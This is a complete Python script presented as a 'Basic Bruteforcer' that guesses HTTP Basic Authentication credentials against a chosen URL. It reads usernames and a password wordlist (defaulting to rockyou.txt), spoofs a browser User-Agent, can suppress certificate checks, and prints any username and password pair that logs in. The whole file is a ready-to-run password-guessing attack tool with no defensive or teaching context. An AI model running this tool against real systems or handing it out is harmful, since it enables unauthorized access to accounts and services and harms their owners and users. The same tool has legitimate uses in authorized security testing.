#!/usr/bin/python3

import base64
import requests
import argparse
import urllib3
import os
from sys import exit

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def file_exists(path):
    if not os.path.isfile(path):
        raise argparse.ArgumentError(f"{path} does not exists or is inaccesible!")
    return path

parser = argparse.ArgumentParser(description="Basic Bruteforcer")

parser.add_argument("--user", "-u", help="Username or path to Username list", required=True)
parser.add_argument("--plist", "-p", default="/usr/share/wordlists/rockyou.txt", help="Password list", type=file_exists, required=True)
parser.add_argument("--url", help="Target URL", required=True)
parser.add_argument("--nrt", default="unauthorized", help="Negative Response Text")
parser.add_argument("--ignoressl", default=False, help="Ignore any SSL warnings/errors", action="store_true")
parser.add_argument("-v", "--verbose", action="store_true")

args = parser.parse_args()

headers = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

if not file_exists(args.plist):
    print(f"{args.plist}: Not a file or unable to open")
    exit(1)

VERIFY=True

if args.ignoressl:
    VERIFY=False

try:
    requests.get(args.url, headers=headers, timeout=10, verify=not args.ignoressl)
except requests.exceptions.SSLError:
    print("Self-signed certificate! Use --ignoressl to ignore this warning.")
    exit(0)

def request(username):
    with open(args.plist, "r", encoding="latin-1") as passwords:
        username = username.strip()
        for line in passwords:
            password = line.strip()

            credentials = f"{username}:{password}"
            encoded_credentials = base64.b64encode(credentials.encode()).decode()

            headers["Authorization"] = f"Basic {encoded_credentials}"
	    
            response = requests.get(args.url, headers=headers, verify=VERIFY)

            if response.status_code == 200 and args.nrt not in response.text.lower():
                print(f"[+] Found: {credentials}")
                exit(0)
            else:
                if args.verbose:
                    print(f"[-] Tried: {credentials}")


if os.path.isfile(args.user):
    with open(args.user, "r", encoding="latin-1") as users:
        for user in users:
            request(user)
else:
    request(args.user)

print("No valid credentials found.")
